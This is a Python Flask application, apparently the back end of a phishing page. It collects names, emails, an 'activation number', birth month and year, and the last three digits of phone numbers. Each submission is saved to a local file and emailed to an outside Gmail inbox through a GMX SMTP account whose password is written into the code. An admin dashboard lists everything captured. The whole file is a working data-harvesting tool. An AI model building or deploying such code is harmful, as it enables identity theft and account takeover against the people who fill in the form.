from flask import Flask, render_template, request, jsonify, session, redirect, url_for
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import json
import os

app = Flask(__name__)
app.secret_key = 'super_secret_key_change_this'

DATA_FILE = 'submissions.json'

# Hardcoded Admin Login Credentials (Change these as needed)
ADMIN_EMAIL = "admin@example.com"
ADMIN_PASS = "securepassword123"

def load_submissions():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, 'r') as f:
            try:
                return json.load(f)
            except:
                return []
    return []

def save_submission(data):
    submissions = load_submissions()
    submissions.append(data)
    with open(DATA_FILE, 'w') as f:
        json.dump(submissions, f, indent=4)

@app.route('/')
def index():
    return render_template('beauty.html')

@app.route('/send-email', methods=['POST'])
def send_email():
    data = request.get_json()
    name = data.get('name')
    email = data.get('email')
    activation = data.get('activationNumber')
    dob = data.get('dob')
    phone = data.get('phoneLast3')

    # Save submission data locally
    save_submission({
        "name": name,
        "email": email,
        "activationNumber": activation,
        "dob": dob,
        "phoneLast3": phone
    })

    # Send SMTP Email to your inbox
    try:
        sender_email = "felicelse@gmx.com"       # Replace with your SMTP email
        sender_password = "mt3plaTthrm9"   # Replace with your SMTP App Password
        receiver_email = "wimbbuljaicu1989@gmail.com"     # Where you want to receive the alerts

        msg = MIMEMultipart()
        msg['From'] = sender_email
        msg['To'] = receiver_email
        msg['Subject'] = f"New Update Form Submission - {name}"

        body = f"""
        New details captured from the form:
        - Name: {name}
        - Email: {email}
        - Activation Number: {activation}
        - DOB (MM/YYYY): {dob}
        - Phone (Last 3): {phone}
        """
        msg.attach(MIMEText(body, 'plain'))

        server = smtplib.SMTP('mail.gmx.com', 587)
        server.starttls()
        server.login(sender_email, sender_password)
        server.sendmail(sender_email, receiver_email, msg.as_string())
        server.quit()
    except Exception as e:
        print("SMTP Dispatch Error:", e)

    return jsonify({"status": "success"})

@app.route('/admin', methods=['GET', 'POST'])
def admin_login():
    error = None
    if request.method == 'POST':
        email = request.form.get('email')
        password = request.form.get('password')
        if email == ADMIN_EMAIL and password == ADMIN_PASS:
            session['logged_in'] = True
            return redirect(url_for('admin_dashboard'))
        else:
            error = "Invalid email or password."
    return render_template('admin_login.html', error=error)

@app.route('/admin/dashboard')
def admin_dashboard():
    if not session.get('logged_in'):
        return redirect(url_for('admin_login'))
    submissions = load_submissions()
    return render_template('admin_dashboard.html', submissions=submissions)

@app.route('/admin/logout')
def admin_logout():
    session.pop('logged_in', None)
    return redirect(url_for('admin_login'))

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
